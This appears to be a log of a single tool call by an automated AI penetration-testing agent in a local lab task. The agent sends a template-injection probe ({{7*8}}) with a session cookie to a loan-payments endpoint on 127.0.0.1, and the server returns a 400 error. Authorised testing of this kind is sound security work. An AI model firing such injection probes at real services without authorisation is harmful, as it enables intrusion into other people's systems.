# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: probe_total_payments_other_par
- **Call ID**: 3JXaU1rQ6jV7MzqeNiCXniuimxE

## Parameters

Parameter generation took **5.61s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_total_payments_other_params",
  "params": {
    "url": "http://127.0.0.1:32785/total_loan_payments",
    "method": "GET",
    "query-params": "principal=10000&payment={{7*8}}&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "https": "auto",
    "keyword": "56"
  },
  "call_expectations": "~3s, expect 56 in monthly_payment field if payment param also vulnerable; confirms full attack surface of this endpoint"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
keyword: "56"
method: GET
query-params: principal=10000&payment={{7*8}}&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (310 bytes):
GET /total_loan_payments?principal=10000&payment=%7B%7B7%2A8%7D%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 87ns, connect: 197.59µs, server: 3.005766ms, total: 3.666977ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 45)
[info] request packet [size:310] saved to /home/djx/yakit-projects/temp/http-request-4090733713.txt
[info] response packet [size:299] saved to /home/djx/yakit-projects/temp/http-response-2664065129.txt
[info] response packet (299 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 09:24:53 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Missing principal, payment or term parameters
[info] searching keyword pattern: 56
``````````

## STDERR

(empty)
